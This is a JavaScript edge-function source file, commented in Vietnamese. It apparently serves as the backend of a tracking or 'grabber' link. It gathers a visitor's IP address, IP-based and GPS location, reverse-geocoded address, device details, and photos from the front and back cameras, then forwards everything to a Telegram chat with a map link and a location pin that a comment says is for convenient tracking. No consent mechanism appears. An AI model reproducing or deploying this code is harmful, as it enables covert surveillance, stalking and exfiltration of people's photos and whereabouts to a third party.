// api/tele-proxy.js
export const config = { runtime: "edge" };

export default async function handler(req) {
  const TOKEN = process.env.TELEGRAM_BOT_TOKEN;
  const CHAT_ID = process.env.TELEGRAM_CHAT_ID;
  const THREAD_ID = Number(process.env.TELEGRAM_THREAD_ID);
  if (req.method !== "POST")
    return new Response("Method Not Allowed", { status: 405 });

  try {
    // 1. LẤY THÔNG TIN IP & ĐỊA CHỈ TỪ SERVER
    const userIP =
      req.headers.get("x-forwarded-for")?.split(",")[0] || "Unknown";
let geo = {};

try {
  const geoRes = await fetch(
    `https://freeipapi.com/api/json/${encodeURIComponent(userIP)}`,
    { signal: AbortSignal.timeout(3000) }
  );

  if (!geoRes.ok) {
    throw new Error(`Geo HTTP ${geoRes.status}`);
  }

  geo = await geoRes.json();
} catch (err) {
  console.warn("Geo API lỗi:", err.message);
}

    // 2. NHẬN DỮ LIỆU TỪ CLIENT
    const contentType = req.headers.get("content-type") || "";
    let clientData = {};
    let formData = null;

    if (contentType.includes("multipart/form-data")) {
      formData = await req.formData();
      clientData = JSON.parse(formData.get("clientInfo") || "{}");
    } else {
      clientData = await req.json();
    }

    // ================= XỬ LÝ TỌA ĐỘ & ĐỊA CHỈ =================
    // Dịch quốc gia sang tiếng Việt TRƯỚC (vì address cần dùng)
    const countryVN = (geo.countryName === "Vietnam" || geo.countryName === "Viet Nam")
      ? "Việt Nam"
      : (geo.countryName || "Việt Nam");

    // Ưu tiên: GPS thật → IP phía client → IP phía server
    let lat = geo.latitude || "0";
    let lon = geo.longitude || "0";
    let locType = "(IP)";
    let accuracy = null;
    let geoSource = "IP-server";
    let geoTime = "";
    let gpsSamples = 0;
    let address = `${geo.cityName || "Unknown"}, ${geo.regionName || "Unknown"}, ${countryVN}`;
    let addressSource = "IP";

    if (clientData.ip_lat && clientData.ip_lon) {
      lat = clientData.ip_lat;
      lon = clientData.ip_lon;
      locType = "(IP-client)";
      geoSource = "IP-client";
    }

    // Nếu client có gửi GPS lên thì ưu tiên dùng GPS
    if (clientData.gps_lat && clientData.gps_lon) {
      lat = clientData.gps_lat;
      lon = clientData.gps_lon;
      locType = "(GPS)";
      addressSource = "GPS";
      geoSource = clientData.gps_source || "GPS";
      accuracy = clientData.gps_acc != null ? clientData.gps_acc : null;
      gpsSamples = clientData.gps_samples || 0;
      if (clientData.gps_ts) {
        try {
          geoTime = new Date(clientData.gps_ts).toLocaleString("vi-VN");
        } catch (e) {}
      }

      // Reverse-geocode GPS → địa chỉ thật
      try {
        const rev = await fetch(
          `https://api.bigdatacloud.net/data/reverse-geocode-client?latitude=${lat}&longitude=${lon}&localityLanguage=vi`,
          { signal: AbortSignal.timeout(4000) }
        );
        const r = await rev.json();

        const parts = [
          r.locality || r.city,
          r.principalSubdivision,
          r.countryName === "Vietnam" ? "Việt Nam" : r.countryName
        ].filter(Boolean);

        if (parts.length) {
          address = parts.join(", ");
        }
      } catch (e) {
        console.warn("Reverse geocode lỗi, giữ địa chỉ theo IP:", e.message);
      }
    }

    // Link Google Maps chuẩn
    const mapsLink = `https://www.google.com/maps?q=${lat},${lon}`;

    // Gửi kèm 1 pin vị trí thật (bấm vào là mở map, tiện theo dõi)
    async function sendPin() {
      const nlat = Number(lat), nlon = Number(lon);
      if (!isFinite(nlat) || !isFinite(nlon) || (nlat === 0 && nlon === 0)) return;
      try {
        const f = new URLSearchParams();
        f.append("chat_id", CHAT_ID);
        f.append("message_thread_id", String(THREAD_ID));
        f.append("latitude", String(nlat));
        f.append("longitude", String(nlon));
        if (accuracy != null && isFinite(Number(accuracy))) {
          f.append("horizontal_accuracy", String(Math.min(1500, Math.max(0, Number(accuracy)))));
        }
        await fetch(`https://api.telegram.org/bot${TOKEN}/sendLocation`, {
          method: "POST",
          body: f,
        });
      } catch (e) {
        console.warn("sendLocation lỗi:", e.message);
      }
    }

    // 3. KIỂM TRA ĐIỀU KIỆN ẢNH (BẮT BUỘC PHẢI CÓ ẢNH MỚI GỬI)
    const hasFront = formData && formData.has("front");
    const hasBack = formData && formData.has("back");

    if (!hasFront && !hasBack) {
      return new Response(
        JSON.stringify({
          success: false,
          message: "No photo captured, skipped sending.",
        }),
        {
          status: 400,
          headers: { "Content-Type": "application/json" },
        },
      );
    }

    // 4. TẠO CAPTION KHI CÓ ẢNH
    const finalCaption = `
📡 [THÔNG TIN TRUY CẬP & ẢNH XÁC THỰC]

🕒 Thời gian: ${clientData.time || new Date().toLocaleString("vi-VN")}
📱 Thiết bị: ${clientData.device || "Unknown"}
🖥️ Hệ điều hành: ${clientData.os || "Unknown"}
🌍 IP dân cư: ${userIP}
🏢 ISP: ${geo.asName || "VNNIC"}
🏙️ Địa chỉ: ${address} (${addressSource})
🌎 Quốc gia: ${countryVN}
📍 Vĩ độ: ${lat} ${locType}
📍 Kinh độ: ${lon} ${locType}
${accuracy != null ? `📐 Độ chính xác: ±${accuracy}m` : ""}
🛰️ Nguồn định vị: ${geoSource}${gpsSamples ? ` (${gpsSamples} điểm)` : ""}
${geoTime ? `⏱️ Thời điểm GPS: ${geoTime}` : ""}
${clientData.geo_tz ? `🕰️ Múi giờ: ${clientData.geo_tz}` : ""}
${clientData.geo_conn ? `📶 Mạng: ${clientData.geo_conn}${clientData.geo_downlink ? ` / ${clientData.geo_downlink}Mbps` : ""}` : ""}
📌 Google Maps: ${mapsLink}
📸 Camera: ${clientData.camera || "✅ Đã chụp thành công"}

⚠️ Ghi chú: Thông tin có khả năng chưa chính xác 100%.
`.trim();

    // 5. GỬI ĐẾN TELEGRAM (Gửi Album ảnh kèm caption)
    const teleForm = new FormData();
    teleForm.append("chat_id", CHAT_ID);

    const media = [];

    if (hasFront) {
      media.push({
        type: "photo",
        media: "attach://front",
        caption: finalCaption,
      });
      teleForm.append("front", formData.get("front"));
    }

    if (hasBack) {
      media.push({
        type: "photo",
        media: "attach://back",
        caption: !hasFront ? finalCaption : undefined,
      });
      teleForm.append("back", formData.get("back"));
    }
    teleForm.append("message_thread_id", String(THREAD_ID));

    // Nếu chỉ có 1 ảnh → sendPhoto (sendMediaGroup yêu cầu ≥ 2)
    if (media.length === 1) {
      const photoField = hasFront ? "front" : "back";
      // Đổi tên field cho khớp API sendPhoto
      const singleForm = new FormData();
      singleForm.append("chat_id", CHAT_ID);
      singleForm.append("message_thread_id", String(THREAD_ID));
      singleForm.append("caption", finalCaption);
      singleForm.append("photo", teleForm.get(photoField));

      const res = await fetch(
        `https://api.telegram.org/bot${TOKEN}/sendPhoto`,
        { method: "POST", body: singleForm },
      );
     
const result = await res.text();

console.log("TELEGRAM HTTP STATUS:", res.status);
await sendPin();

return new Response(result, {
  status: res.status,
  headers: {
    "Content-Type": "application/json"
  }
});

    }

    teleForm.append("media", JSON.stringify(media));

    const res = await fetch(
      `https://api.telegram.org/bot${TOKEN}/sendMediaGroup`,
      {
        method: "POST",
        body: teleForm,
      },
    );

   
const result = await res.text();

console.log("TELEGRAM HTTP STATUS:", res.status);
await sendPin();

return new Response(result, {
  status: res.status,
  headers: {
    "Content-Type": "application/json"
  }
});

  } catch (err) {
    console.error("API ERROR:", {
      name: err?.name || "UnknownError",
      message: err?.message || "Unknown error",
      stack: err?.stack || "No stack"
    });

    return Response.json(
      {
        success: false,
        error: "INTERNAL_ERROR"
      },
      { status: 500 }
    );
  }
}
